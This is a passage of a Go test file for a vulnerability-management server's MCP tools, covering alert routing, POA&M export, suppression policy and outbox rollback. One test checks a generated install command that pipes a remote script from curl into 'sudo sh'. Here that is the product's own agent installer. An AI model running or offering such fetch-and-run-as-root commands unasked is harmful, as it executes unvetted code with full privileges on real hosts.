		host := models.Host{
			ID:              fmt.Sprintf("hst_reconcile_%d", i),
			WorkspaceID:     ws,
			Hostname:        fmt.Sprintf("reconcile-%d", i),
			OS:              "linux",
			Distro:          "Ubuntu",
			Status:          models.HostStatusOnline,
			LastHeartbeatAt: now,
			CreatedAt:       now,
		}
		if err := st.UpsertHost(ctx, host); err != nil {
			t.Fatalf("UpsertHost: %v", err)
		}
		snap := models.Snapshot{
			ID:          "snap_" + host.ID,
			WorkspaceID: ws,
			HostID:      host.ID,
			CollectedAt: now,
			CreatedAt:   now,
			Facts: models.SnapshotFacts{
				Host:       models.HostMetadata{Hostname: host.Hostname, OS: "linux", Distro: "Ubuntu"},
				Compliance: &models.CompliancePosture{},
			},
		}
		if err := st.CreateSnapshot(ctx, snap); err != nil {
			t.Fatalf("CreateSnapshot: %v", err)
		}
		host.LatestSnapshotID = snap.ID
		host.LastSnapshotAt = &snap.CollectedAt
		if err := st.UpsertHost(ctx, host); err != nil {
			t.Fatalf("UpsertHost snapshot: %v", err)
		}
	}
	counting := &policyReconcileCountingStore{Store: st}
	s.store = counting
	token := createKey(t, a, "reconcile-writer", auth.ScopeRead, auth.ScopeWrite)
	if _, text, isErr := callTool(t, s, token, "update_policy", map[string]any{
		"compliance_baseline": models.BaselineFedRAMPModerate,
	}); isErr {
		t.Fatalf("update_policy error: %s", text)
	}
	if counting.legacyListHosts != 0 || counting.legacyGetLatest != 0 || counting.legacyListFindings != 0 {
		t.Fatalf("reconcile used N+1 calls: listHosts=%d getLatest=%d listFindings=%d", counting.legacyListHosts, counting.legacyGetLatest, counting.legacyListFindings)
	}
	if counting.listHostsPage == 0 || counting.bulkLatest == 0 {
		t.Fatalf("reconcile did not use paged/bulk store methods: listHostsPage=%d bulkLatest=%d", counting.listHostsPage, counting.bulkLatest)
	}
	findings, err := st.ListFindings(ctx, ws, store.FindingFilter{})
	if err != nil {
		t.Fatalf("ListFindings: %v", err)
	}
	complianceFindings := 0
	for _, f := range findings {
		if f.Category == models.CategoryCompliance {
			complianceFindings++
		}
	}
	if complianceFindings == 0 {
		t.Fatal("reconcile did not persist compliance findings")
	}
}

func TestAlertChannelAndWakeupRouteOptionsPreserveAndClear(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	writer := createKey(t, a, "routing-writer", auth.ScopeRead, auth.ScopeWrite)

	result, text, isErr := callTool(t, s, writer, "upsert_alert_channel", map[string]any{
		"name":             "Routed webhook",
		"type":             "webhook",
		"enabled":          true,
		"min_severity":     "high",
		"host_tags":        map[string]string{"env": "prod", "role": "web"},
		"categories":       []string{"cve", "exposure"},
		"timeout_seconds":  12,
		"payload_mode":     "compact",
		"cooldown_minutes": 15,
		"config":           map[string]string{"url": "https://example.com/hook"},
	})
	if isErr {
		t.Fatalf("upsert_alert_channel route options error: %s", text)
	}
	channel := asMap(t, result["channel"])
	channelID, _ := channel["id"].(string)
	if channel["payload_mode"] != "compact" || channel["timeout_seconds"] != float64(12) || channel["cooldown_minutes"] != float64(15) {
		t.Errorf("channel route fields = %+v", channel)
	}
	if tags := asMap(t, channel["host_tags"]); tags["env"] != "prod" || tags["role"] != "web" {
		t.Errorf("channel host_tags = %+v", channel["host_tags"])
	}
	if cats := asStrings(t, channel["categories"]); !containsValue(cats, "cve") || !containsValue(cats, "exposure") {
		t.Errorf("channel categories = %v", cats)
	}

	result, text, isErr = callTool(t, s, writer, "upsert_alert_channel", map[string]any{
		"id":     channelID,
		"name":   "Routed webhook v2",
		"type":   "webhook",
		"config": map[string]string{"url": "https://example.com/hook"},
	})
	if isErr {
		t.Fatalf("update alert channel error: %s", text)
	}
	channel = asMap(t, result["channel"])
	if channel["enabled"] != true || channel["min_severity"] != "high" ||
		channel["payload_mode"] != "compact" || channel["timeout_seconds"] != float64(12) || channel["cooldown_minutes"] != float64(15) {
		t.Errorf("alert update did not preserve fields: %+v", channel)
	}
	if tags := asMap(t, channel["host_tags"]); tags["env"] != "prod" {
		t.Errorf("alert update did not preserve host_tags: %+v", channel["host_tags"])
	}
	if cats := asStrings(t, channel["categories"]); !containsValue(cats, "cve") {
		t.Errorf("alert update did not preserve categories: %v", cats)
	}

	for name, args := range map[string]map[string]any{
		"compact on discord": {
			"name": "Bad compact", "type": "discord", "enabled": true, "payload_mode": "compact",
			"config": map[string]string{"webhook_url": "https://example.com/hook"},
		},
		"invalid category": {
			"name": "Bad category", "type": "webhook", "enabled": true, "categories": []string{"bogus"},
			"config": map[string]string{"url": "https://example.com/hook"},
		},
		"timeout range": {
			"name": "Bad timeout", "type": "webhook", "enabled": true, "timeout_seconds": 0,
			"config": map[string]string{"url": "https://example.com/hook"},
		},
		"cooldown range": {
			"name": "Bad cooldown", "type": "webhook", "enabled": true, "cooldown_minutes": 43201,
			"config": map[string]string{"url": "https://example.com/hook"},
		},
	} {
		if _, text, isErr := callTool(t, s, writer, "upsert_alert_channel", args); !isErr {
			t.Errorf("upsert_alert_channel accepted %s: %s", name, text)
		}
	}

	result, text, isErr = callTool(t, s, writer, "upsert_alert_channel", map[string]any{
		"id":               channelID,
		"name":             "Routed webhook v2",
		"type":             "webhook",
		"clear_host_tags":  true,
		"clear_categories": true,
		"config":           map[string]string{"url": "https://example.com/hook"},
	})
	if isErr {
		t.Fatalf("clear alert route options error: %s", text)
	}
	channel = asMap(t, result["channel"])
	if _, ok := channel["host_tags"]; ok {
		t.Errorf("clear_host_tags did not clear: %+v", channel["host_tags"])
	}
	if _, ok := channel["categories"]; ok {
		t.Errorf("clear_categories did not clear: %+v", channel["categories"])
	}
	result, text, isErr = callTool(t, s, writer, "upsert_alert_channel", map[string]any{
		"id":               channelID,
		"name":             "Routed webhook v2",
		"type":             "webhook",
		"timeout_seconds":  nil,
		"payload_mode":     nil,
		"cooldown_minutes": nil,
		"config":           map[string]string{"url": "https://example.com/hook"},
	})
	if isErr {
		t.Fatalf("clear alert route scalars error: %s", text)
	}
	channel = asMap(t, result["channel"])
	for _, field := range []string{"timeout_seconds", "payload_mode", "cooldown_minutes"} {
		if _, ok := channel[field]; ok {
			t.Errorf("clearing %s left value: %+v", field, channel[field])
		}
	}
	storedChannel, err := st.GetAlertChannel(ctx, models.DefaultWorkspaceID, channelID)
	if err != nil {
		t.Fatalf("GetAlertChannel: %v", err)
	}
	if storedChannel.RouteOptions.HasUpdate() || storedChannel.CooldownMinutes != nil {
		t.Errorf("stored alert route not cleared: %+v", storedChannel.RouteOptions)
	}

	result, text, isErr = callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"name":              "Routed wakeup",
		"target_type":       "agent_webhook",
		"enabled":           true,
		"min_severity":      "critical",
		"events":            []string{"kev_cve", "finding_opened"},
		"cooldown_minutes":  7,
		"max_per_hour":      3,
		"repeat_mode":       "once",
		"include_mcp_token": true,
		"host_tags":         map[string]string{"env": "prod"},
		"categories":        []string{"cve"},
		"timeout_seconds":   9,
		"payload_mode":      "compact",
		"config":            map[string]string{"url": "https://hooks.example.com/wake"},
	})
	if isErr {
		t.Fatalf("upsert_wakeup route options error: %s", text)
	}
	wakeup := asMap(t, result["wakeup"])
	wakeupID, _ := wakeup["id"].(string)
	if wakeup["host_tags"] == nil || wakeup["payload_mode"] != "compact" || wakeup["timeout_seconds"] != float64(9) {
		t.Errorf("wakeup route fields = %+v", wakeup)
	}

	result, text, isErr = callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"id":          wakeupID,
		"name":        "Routed wakeup v2",
		"target_type": "agent_webhook",
		"config":      map[string]string{"url": "https://hooks.example.com/wake"},
	})
	if isErr {
		t.Fatalf("update wakeup error: %s", text)
	}
	wakeup = asMap(t, result["wakeup"])
	if wakeup["enabled"] != true || wakeup["min_severity"] != "critical" ||
		wakeup["cooldown_minutes"] != float64(7) || wakeup["max_per_hour"] != float64(3) ||
		wakeup["repeat_mode"] != "once" || wakeup["include_mcp_token"] != true ||
		wakeup["payload_mode"] != "compact" || wakeup["timeout_seconds"] != float64(9) {
		t.Errorf("wakeup update did not preserve fields: %+v", wakeup)
	}
	if events := asStrings(t, wakeup["events"]); len(events) != 2 || !containsValue(events, "kev_cve") {
		t.Errorf("wakeup update events = %v", events)
	}
	if tags := asMap(t, wakeup["host_tags"]); tags["env"] != "prod" {
		t.Errorf("wakeup update host_tags = %+v", wakeup["host_tags"])
	}
	if cats := asStrings(t, wakeup["categories"]); !containsValue(cats, "cve") {
		t.Errorf("wakeup update categories = %v", cats)
	}

	for name, args := range map[string]map[string]any{
		"compact on openclaw": {
			"name": "Bad compact", "target_type": "openclaw", "payload_mode": "compact",
			"config": map[string]string{"url": "https://hooks.example.com/wake"},
		},
		"invalid event": {
			"name": "Bad event", "target_type": "agent_webhook", "events": []string{"bogus"},
			"config": map[string]string{"url": "https://hooks.example.com/wake"},
		},
		"invalid category": {
			"name": "Bad category", "target_type": "agent_webhook", "categories": []string{"bogus"},
			"config": map[string]string{"url": "https://hooks.example.com/wake"},
		},
	} {
		if _, text, isErr := callTool(t, s, writer, "upsert_wakeup", args); !isErr {
			t.Errorf("upsert_wakeup accepted %s: %s", name, text)
		}
	}

	result, text, isErr = callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"id":                wakeupID,
		"name":              "Routed wakeup v2",
		"target_type":       "agent_webhook",
		"enabled":           false,
		"min_severity":      "low",
		"events":            []string{"attack_path"},
		"cooldown_minutes":  12,
		"max_per_hour":      4,
		"repeat_mode":       "cooldown",
		"include_mcp_token": false,
		"clear_host_tags":   true,
		"clear_categories":  true,
		"timeout_seconds":   nil,
		"payload_mode":      nil,
		"config":            map[string]string{"url": "https://hooks.example.com/wake"},
	})
	if isErr {
		t.Fatalf("clear wakeup route options error: %s", text)
	}
	wakeup = asMap(t, result["wakeup"])
	if wakeup["enabled"] != false || wakeup["min_severity"] != "low" ||
		wakeup["cooldown_minutes"] != float64(12) || wakeup["max_per_hour"] != float64(4) ||
		wakeup["repeat_mode"] != "cooldown" || wakeup["include_mcp_token"] != false {
		t.Errorf("wakeup update did not apply fields: %+v", wakeup)
	}
	for _, field := range []string{"host_tags", "categories", "timeout_seconds", "payload_mode"} {
		if _, ok := wakeup[field]; ok {
			t.Errorf("cleared wakeup %s left value: %+v", field, wakeup[field])
		}
	}
	storedWakeup, err := st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, wakeupID)
	if err != nil {
		t.Fatalf("GetAgentWakeup: %v", err)
	}
	if storedWakeup.RouteOptions.HasUpdate() {
		t.Errorf("stored wakeup route not cleared: %+v", storedWakeup.RouteOptions)
	}
}

func TestExportPOAMFiltersProjectionAndVerifiedClosures(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	host, _ := seedHost(t, st)
	if _, err := st.SetHostTags(ctx, models.DefaultWorkspaceID, host.ID, map[string]string{"env": "prod"}, time.Now().UTC()); err != nil {
		t.Fatalf("SetHostTags: %v", err)
	}
	reader := createKey(t, a, "poam-reader", auth.ScopeRead)

	result, text, isErr := callTool(t, s, reader, "export_poam", map[string]any{
		"columns": []string{"poam_id", "controls", "severity", "kev", "status", "scheduled_completion_date"},
	})
	if isErr {
		t.Fatalf("export_poam columns error: %s", text)
	}
	if result["total"] != float64(1) {
		t.Fatalf("export_poam total = %v, want 1", result["total"])
	}
	rows := asSlice(t, result["rows"])
	if len(rows) != 1 {
		t.Fatalf("export_poam rows = %d, want 1", len(rows))
	}
	row := asMap(t, rows[0])
	if len(row) != 6 {
		t.Errorf("projected row keys = %+v, want 6 keys", row)
	}
	if controls := asStrings(t, row["controls"]); !containsValue(controls, "SC-7") {
		t.Errorf("projected row controls = %v", controls)
	}
	if row["status"] != string(models.FindingStatusOpen) || row["kev"] != false {
		t.Errorf("projected row status/kev = %+v", row)
	}
	if sched, _ := row["scheduled_completion_date"].(string); sched == "" {
		t.Errorf("projected scheduled_completion_date = %q", sched)
	}
	if _, ok := result["sla_schedule"]; !ok {
		t.Error("export_poam missing sla_schedule")
	}
	if result["custom_slas"] != false {
		t.Errorf("export_poam custom_slas = %v", result["custom_slas"])
	}

	result, text, isErr = callTool(t, s, reader, "export_poam", map[string]any{"tags": map[string]string{"env": "prod"}})
	if isErr {
		t.Fatalf("export_poam tags error: %s", text)
	}
	if result["total"] != float64(1) {
		t.Errorf("export_poam tags total = %v, want 1", result["total"])
	}
	result, text, isErr = callTool(t, s, reader, "export_poam", map[string]any{"tags": map[string]string{"env": "staging"}})
	if isErr {
		t.Fatalf("export_poam unmatched tags error: %s", text)
	}
	if result["total"] != float64(0) {
		t.Errorf("export_poam unmatched tags total = %v, want 0", result["total"])
	}
	if _, text, isErr = callTool(t, s, reader, "export_poam", map[string]any{"columns": []string{"bogus"}}); !isErr {
		t.Errorf("export_poam accepted invalid column: %s", text)
	}
	if _, text, isErr = callTool(t, s, reader, "export_poam", map[string]any{"tags": map[string]string{"bad key": "v"}}); !isErr {
		t.Errorf("export_poam accepted invalid tags: %s", text)
	}

	exportOnly := createKey(t, a, "poam-export-only", models.PermComplianceExport)
	_, text, isErr = callTool(t, s, exportOnly, "export_poam", map[string]any{"include_verified": true})
	if !isErr || text != "forbidden: include_verified requires compliance:export and findings:read" {
		t.Fatalf("include_verified without findings:read error = %q isErr = %v", text, isErr)
	}
	exportFindings := createKey(t, a, "poam-export-findings", models.PermComplianceExport, models.PermFindingsRead)

	const closureCaseID = "case_poam_closure"
	const closureHostID = "hst_poam_closure"
	createVerifiedProofFixture(t, st, models.DefaultWorkspaceID, closureHostID, closureCaseID, []proofFixtureFinding{
		{id: "fnd_poam_closure", category: models.CategoryCVE},
	})

	result, text, isErr = callTool(t, s, exportFindings, "export_poam", map[string]any{
		"include_verified": true,
		"status":           "verified",
		"columns":          []string{"status", "asset_identifier", "controls"},
	})
	if isErr {
		t.Fatalf("export_poam verified columns error: %s", text)
	}
	verifiedRows := asSlice(t, result["rows"])
	if len(verifiedRows) != 1 || result["total"] != float64(1) {
		t.Fatalf("verified rows = %d total = %v, want 1", len(verifiedRows), result["total"])
	}
	verified := asMap(t, verifiedRows[0])
	if verified["status"] != "verified" || !strings.HasPrefix(fmt.Sprint(verified["asset_identifier"]), closureHostID) {
		t.Errorf("verified projected row = %+v", verified)
	}
	if controls := asStrings(t, verified["controls"]); len(controls) == 0 {
		t.Errorf("verified row missing controls: %+v", verified)
	}

	result, text, isErr = callTool(t, s, exportFindings, "export_poam", map[string]any{
		"include_verified": true,
		"status":           "verified",
	})
	if isErr {
		t.Fatalf("export_poam verified closure rows error: %s", text)
	}
	closureRows := asSlice(t, result["rows"])
	if len(closureRows) != 1 {
		t.Fatalf("closure rows = %d, want 1", len(closureRows))
	}
	closureRow := asMap(t, closureRows[0])
	if closureRow["CaseID"] != closureCaseID {
		t.Errorf("closure row CaseID = %v, want %s", closureRow["CaseID"], closureCaseID)
	}
	if item := asMap(t, closureRow["Item"]); item["status"] != "verified" {
		t.Errorf("closure row item status = %v, want verified", item["status"])
	}
	result, text, isErr = callTool(t, s, exportFindings, "export_poam", map[string]any{
		"include_verified": true,
		"status":           "open",
		"columns":          []string{"status"},
	})
	if isErr {
		t.Fatalf("export_poam open with verified error: %s", text)
	}
	for _, raw := range asSlice(t, result["rows"]) {
		if asMap(t, raw)["status"] != string(models.FindingStatusOpen) {
			t.Errorf("open filter returned non-open row: %+v", raw)
		}
	}
}

func TestGetAgentInstallCommandProvisioningFlags(t *testing.T) {
	t.Parallel()
	s, _, a := newTestServer(t)
	writer := createKey(t, a, "install-writer", auth.ScopeRead, auth.ScopeWrite)

	result, text, isErr := callTool(t, s, writer, "get_agent_install_command", map[string]any{
		"enable_logs":           true,
		"enable_ebpf":           true,
		"canary_paths":          []string{"/etc/canary"},
		"fim_paths":             []string{"/etc/app"},
		"tags":                  map[string]string{"env": "prod"},
		"log_paths":             []string{"auth=/var/log/auth.log", "audit=/var/log/audit/audit.log"},
		"firewall_log_paths":    []string{"/var/log/firewall.log"},
		"tls_paths":             []string{"/etc/ssl/*.pem"},
		"tls_endpoints":         []string{"example.com:443"},
		"use_default_tls_paths": false,
		"interval":              "30s",
		"inventory_interval":    "15m",
		"heartbeat":             "45s",
		"logs_interval":         "1m",
		"runtime_interval":      "20s",
		"log_cursor_file":       "/var/lib/vulnfrog-agent/log-cursor.json",
		"journald_fallback":     false,
		"log_max_bytes":         65536,
		"log_max_events":        100,
		"docker_socket":         "/run/docker.sock",
		"podman_socket":         "/run/podman/podman.sock",
		"retain_process_args":   true,
		"tls_min_version":       "1.2",
		"replace_config":        true,
	})
	if isErr {
		t.Fatalf("get_agent_install_command provisioning error: %s", text)
	}
	command, _ := result["install_command"].(string)
	prefix := `curl -fsSL --proto '=https' --proto-redir '=https' 'https://vulnfrog.test/install.sh' | sudo sh -s -- --pair --workspace 'ws_default'`
	if !strings.HasPrefix(command, prefix) {
		t.Errorf("install command prefix = %q, want %q", command, prefix)
	}
	for _, want := range []string{
		"--enable-logs", "--enable-ebpf",
		"--agent-tls-min-version '1.2'",
		"--interval '30s'", "--inventory-interval '15m'", "--heartbeat '45s'",
		"--logs-interval '1m'", "--log-cursor '/var/lib/vulnfrog-agent/log-cursor.json'",
		"--journald-fallback='false'", "--log-max-bytes '65536'", "--log-max-events '100'",
		"--runtime-interval '20s'", "--use-default-tls-paths='false'",
		"--docker-socket '/run/docker.sock'", "--podman-socket '/run/podman/podman.sock'",
		"--retain-process-args='true'", "--tag 'env=prod'",
		"--fim-path '/etc/app'", "--canary-path '/etc/canary'",
		"--log-path 'auth=/var/log/auth.log'", "--log-path 'audit=/var/log/audit/audit.log'",
		"--log-path 'firewall=/var/log/firewall.log'",
		"--tls-paths '/etc/ssl/*.pem'", "--tls-endpoints 'example.com:443'",
		"--replace-agent-config",
	} {
		if !strings.Contains(command, want) {
			t.Errorf("install command missing %q: %s", want, command)
		}
	}

	result, text, isErr = callTool(t, s, writer, "get_agent_install_command", map[string]any{
		"use_enroll_token": true,
		"enable_ebpf":      true,
		"interval":         "10s",
	})
	if isErr {
		t.Fatalf("get_agent_install_command token provisioning error: %s", text)
	}
	tokenCommand, _ := result["install_command"].(string)
	if !strings.HasPrefix(tokenCommand, "export VULNFROG_ENROLL_TOKEN='vfe_") ||
		!strings.HasSuffix(tokenCommand, " | sudo --preserve-env=VULNFROG_ENROLL_TOKEN sh -s -- --enable-ebpf --interval '10s'") {
		t.Errorf("token install command = %q", tokenCommand)
	}

	invalid := []map[string]any{
		{"log_cursor_file": "/tmp/outside.cursor"},
		{"log_cursor_file": "/var/lib/vulnfrog-agent/agent.token"},
		{"log_paths": []string{"bad=/var/log/auth.log"}},
		{"log_paths": []string{"/var/log/auth.log"}},
		{"interval": "not-a-duration"},
		{"log_max_bytes": 1},
		{"log_max_events": 0},
		{"tls_min_version": "1.1"},
		{"tls_endpoints": []string{"bad endpoint"}},
		{"canary_paths": []string{"relative/canary"}},
		{"fim_paths": []string{"relative/fim"}},
	}
	for _, args := range invalid {
		if _, text, isErr := callTool(t, s, writer, "get_agent_install_command", args); !isErr {
			t.Errorf("get_agent_install_command accepted invalid args %v: %s", args, text)
		}
	}
}

func TestSuppressFindingPolicyEnforcement(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	host, finding := seedHost(t, st)
	writer := createKey(t, a, "suppress-writer", auth.ScopeRead, auth.ScopeWrite)

	if _, text, isErr := callTool(t, s, writer, "update_policy", map[string]any{
		"require_suppression_reason": true,
		"max_suppression_hours":      24,
	}); isErr {
		t.Fatalf("update_policy error: %s", text)
	}

	if _, text, isErr := callTool(t, s, writer, "suppress_finding", map[string]any{
		"fingerprint":   finding.Fingerprint,
		"host_id":       host.ID,
		"expires_hours": 1,
	}); !isErr || !strings.Contains(text, "suppression reason is required by workspace policy") {
		t.Errorf("missing reason error = %q isErr = %v", text, isErr)
	}
	if _, text, isErr := callTool(t, s, writer, "suppress_finding", map[string]any{
		"fingerprint":   finding.Fingerprint,
		"reason":        "   ",
		"host_id":       host.ID,
		"expires_hours": 1,
	}); !isErr || !strings.Contains(text, "suppression reason is required by workspace policy") {
		t.Errorf("blank reason error = %q isErr = %v", text, isErr)
	}
	if _, text, isErr := callTool(t, s, writer, "suppress_finding", map[string]any{
		"fingerprint": finding.Fingerprint,
		"reason":      "accepted risk",
		"host_id":     host.ID,
	}); !isErr || !strings.Contains(text, "suppression expires_hours is required by workspace policy") || !strings.Contains(text, "24") {
		t.Errorf("missing expiry error = %q isErr = %v", text, isErr)
	}
	if _, text, isErr := callTool(t, s, writer, "suppress_finding", map[string]any{
		"fingerprint":   finding.Fingerprint,
		"reason":        "accepted risk",
		"host_id":       host.ID,
		"expires_hours": 25,
	}); !isErr || !strings.Contains(text, "exceeds workspace policy max_suppression_hours (24)") {
		t.Errorf("over-cap expiry error = %q isErr = %v", text, isErr)
	}
	if _, text, isErr := callTool(t, s, writer, "suppress_finding", map[string]any{
		"fingerprint":   finding.Fingerprint,
		"reason":        "accepted risk",
		"host_id":       host.ID,
		"expires_hours": -1,
	}); !isErr || !strings.Contains(text, "expires_hours must be zero or greater") {
		t.Errorf("negative expiry error = %q isErr = %v", text, isErr)
	}
	if _, text, isErr := callTool(t, s, writer, "suppress_finding", map[string]any{
		"fingerprint":   finding.Fingerprint,
		"reason":        "accepted risk",
		"host_id":       host.ID,
		"expires_hours": 24,
	}); isErr {
		t.Fatalf("valid suppress error: %s", text)
	}

	if _, text, isErr := callTool(t, s, writer, "update_policy", map[string]any{
		"require_suppression_reason": false,
		"max_suppression_hours":      nil,
	}); isErr {
		t.Fatalf("clear suppression policy error: %s", text)
	}
	if _, text, isErr := callTool(t, s, writer, "suppress_finding", map[string]any{
		"fingerprint": finding.Fingerprint,
		"host_id":     host.ID,
	}); isErr {
		t.Fatalf("suppress without reason after policy clear error: %s", text)
	}
}

type mcpRouteProbeStore struct {
	store.Store
	mu             sync.Mutex
	failEnqueue    bool
	armed          bool
	expectRollback bool
	cancelOnce     context.CancelFunc
	enqueueCtxErr  error
	rollbackCtxErr error
	onEnqueue      func(models.DeliveryOutboxItem)
}

func (s *mcpRouteProbeStore) EnqueueDelivery(ctx context.Context, item models.DeliveryOutboxItem) (bool, error) {
	s.mu.Lock()
	onEnqueue := s.onEnqueue
	fail := s.failEnqueue
	s.enqueueCtxErr = ctx.Err()
	s.mu.Unlock()
	if onEnqueue != nil {
		onEnqueue(item)
	}
	if fail {
		return false, errors.New("injected route recheck enqueue failure")
	}
	return s.Store.EnqueueDelivery(ctx, item)
}

func (s *mcpRouteProbeStore) armRollback(cancel context.CancelFunc) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.failEnqueue = true
	s.armed = true
	s.expectRollback = false
	s.cancelOnce = cancel
	s.enqueueCtxErr = nil
	s.rollbackCtxErr = nil
}

func (s *mcpRouteProbeStore) upsert(ctx context.Context, call func() error) error {
	s.mu.Lock()
	first := s.armed
	if first {
		s.armed = false
		s.expectRollback = true
	}
	if !first && s.expectRollback {
		s.expectRollback = false
		s.rollbackCtxErr = ctx.Err()
	}
	cancel := s.cancelOnce
	s.mu.Unlock()
	err := call()
	if first && err == nil && cancel != nil {
		cancel()
	}
	return err
}

func (s *mcpRouteProbeStore) UpsertAlertChannel(ctx context.Context, ch models.AlertChannel) error {
	return s.upsert(ctx, func() error { return s.Store.UpsertAlertChannel(ctx, ch) })
}

func (s *mcpRouteProbeStore) UpsertAgentWakeupIfAuthorized(ctx context.Context, w models.AgentWakeup, allow bool) error {
	return s.upsert(ctx, func() error { return s.Store.UpsertAgentWakeupIfAuthorized(ctx, w, allow) })
}

func (s *mcpRouteProbeStore) UpsertPolicy(ctx context.Context, policy models.Policy) error {
	return s.upsert(ctx, func() error { return s.Store.UpsertPolicy(ctx, policy) })
}

func TestMCPRouteUpdatesStageRecheckOutbox(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	writer := createKey(t, a, "route-writer", auth.ScopeRead, auth.ScopeWrite)
	probe := &mcpRouteProbeStore{Store: st}
	staged := 0
	probe.onEnqueue = func(item models.DeliveryOutboxItem) {
		staged++
		var payload struct {
			TargetKind       string `json:"target_kind"`
			TargetID         string `json:"target_id"`
			ExpectedRouteSig string `json:"expected_route_sig"`
		}
		if err := json.Unmarshal([]byte(item.PayloadJSON), &payload); err != nil {
			t.Fatalf("decode staged payload: %v", err)
		}
		switch payload.TargetKind {
		case "alert_channel":
			ch, err := st.GetAlertChannel(ctx, models.DefaultWorkspaceID, payload.TargetID)
			if err != nil || api.AlertRouteSig(*ch) != payload.ExpectedRouteSig {
				t.Fatalf("alert channel not persisted before staging: err=%v", err)
			}
		case "wakeup":
			w, err := st.GetAgentWakeup(ctx, models.DefaultWorkspaceID, payload.TargetID)
			if err != nil || api.WakeupRouteSig(*w) != payload.ExpectedRouteSig {
				t.Fatalf("wakeup not persisted before staging: err=%v", err)
			}
		default:
			p, err := st.GetPolicy(ctx, models.DefaultWorkspaceID)
			if err != nil || api.PolicyRouteSig(*p) != payload.ExpectedRouteSig {
				t.Fatalf("policy not persisted before staging: err=%v", err)
			}
		}
	}
	s.store = probe

	claimCaseOpened := func() []models.DeliveryOutboxItem {
		t.Helper()
		items, err := st.ClaimPendingDeliveriesByKinds(ctx, []string{models.DeliveryKindCaseOpened}, time.Now().UTC().Add(time.Minute), time.Minute, 20)
		if err != nil {
			t.Fatalf("claim case_opened outbox: %v", err)
		}
		return items
	}
	decodePayload := func(item models.DeliveryOutboxItem) map[string]any {
		t.Helper()
		var payload map[string]any
		if err := json.Unmarshal([]byte(item.PayloadJSON), &payload); err != nil {
			t.Fatalf("decode route recheck payload: %v", err)
		}
		return payload
	}

	result, text, isErr := callTool(t, s, writer, "upsert_alert_channel", map[string]any{
		"name": "route-hook", "type": "webhook", "enabled": true, "min_severity": "high",
		"config": map[string]string{"url": "https://example.com/hook"},
	})
	if isErr {
		t.Fatalf("create alert channel error: %s", text)
	}
	channelID := asMap(t, result["channel"])["id"].(string)
	if items := claimCaseOpened(); len(items) != 0 {
		t.Fatalf("alert channel create staged route recheck: %+v", items)
	}
	if _, text, isErr = callTool(t, s, writer, "upsert_alert_channel", map[string]any{
		"id": channelID, "name": "route-hook", "type": "webhook", "enabled": true, "min_severity": "medium",
		"config": map[string]string{"url": "https://example.com/hook"},
	}); isErr {
		t.Fatalf("update alert channel error: %s", text)
	}
	items := claimCaseOpened()
	if len(items) != 1 || items[0].Kind != models.DeliveryKindCaseOpened || !strings.Contains(items[0].DedupeKey, "route_recheck:channel_route:alert_channel:"+channelID) {
		t.Fatalf("alert channel update outbox = %+v", items)
	}
	payload := decodePayload(items[0])
	if payload["route_recheck"] != true || payload["target_kind"] != "alert_channel" || payload["target_id"] != channelID || payload["expected_route_sig"] == nil || payload["expected_route_sig"] == "" {
		t.Fatalf("alert channel route recheck payload = %+v", payload)
	}

	result, text, isErr = callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"name": "route-wakeup", "target_type": "agent_webhook", "min_severity": "high",
		"config": map[string]string{"url": "https://example.com/wakeup"},
	})
	if isErr {
		t.Fatalf("create wakeup error: %s", text)
	}
	wakeupID := asMap(t, result["wakeup"])["id"].(string)
	if items := claimCaseOpened(); len(items) != 0 {
		t.Fatalf("wakeup create staged route recheck: %+v", items)
	}
	if _, text, isErr = callTool(t, s, writer, "upsert_wakeup", map[string]any{
		"id": wakeupID, "name": "route-wakeup", "target_type": "agent_webhook", "min_severity": "critical",
		"config": map[string]string{"url": "https://example.com/wakeup"},
	}); isErr {
		t.Fatalf("update wakeup error: %s", text)
	}
	items = claimCaseOpened()
	if len(items) != 1 || items[0].Kind != models.DeliveryKindCaseOpened || !strings.Contains(items[0].DedupeKey, "route_recheck:wakeup_route:wakeup:"+wakeupID) {
		t.Fatalf("wakeup update outbox = %+v", items)
	}
	payload = decodePayload(items[0])
	if payload["route_recheck"] != true || payload["target_kind"] != "wakeup" || payload["target_id"] != wakeupID || payload["expected_route_sig"] == nil || payload["expected_route_sig"] == "" {
		t.Fatalf("wakeup route recheck payload = %+v", payload)
	}

	if _, text, isErr = callTool(t, s, writer, "update_policy", map[string]any{"min_alert_severity": "critical"}); isErr {
		t.Fatalf("update policy floor error: %s", text)
	}
	items = claimCaseOpened()
	if len(items) != 1 || items[0].Kind != models.DeliveryKindCaseOpened || !strings.Contains(items[0].DedupeKey, "route_recheck:policy_floor") {
		t.Fatalf("policy floor update outbox = %+v", items)
	}
	payload = decodePayload(items[0])
	if payload["route_recheck"] != true || payload["expected_route_sig"] == nil || payload["expected_route_sig"] == "" {
		t.Fatalf("policy floor route recheck payload = %+v", payload)
	}
	if staged != 3 {
		t.Fatalf("staged route recheck count = %d, want 3", staged)
	}
}

func TestMCPRouteRecheckRollbackUsesUncancelledContext(t *testing.T) {
	t.Parallel()
	t.Run("alert channel", func(t *testing.T) {
		t.Parallel()
		s, st, a := newTestServer(t)
		probe := &mcpRouteProbeStore{Store: st}
		s.store = probe
		ctx := context.Background()
		writer := createKey(t, a, "rollback-channel-writer", auth.ScopeRead, auth.ScopeWrite)
		result, text, isErr := callTool(t, s, writer, "upsert_alert_channel", map[string]any{
			"name": "rollback-channel", "type": "webhook", "enabled": true, "min_severity": "high",
			"config": map[string]string{"url": "https://example.com/hook"},
		})
		if isErr {
			t.Fatalf("create alert channel error: %s", text)
		}
		channelID := asMap(t, result["channel"])["id"].(string)
		reqCtx, cancel := context.WithCancel(ctx)
		defer cancel()
		probe.armRollback(cancel)
		_, text, isErr = callToolWithContext(t, reqCtx, s, writer, "upsert_alert_channel", map[string]any{
			"id": channelID, "name": "rollback-channel", "type": "webhook", "min_severity": "critical",
			"config": map[string]string{"url": "https://example.com/hook"},
		})
		if !isErr || !strings.Contains(text, "injected route recheck enqueue failure") {
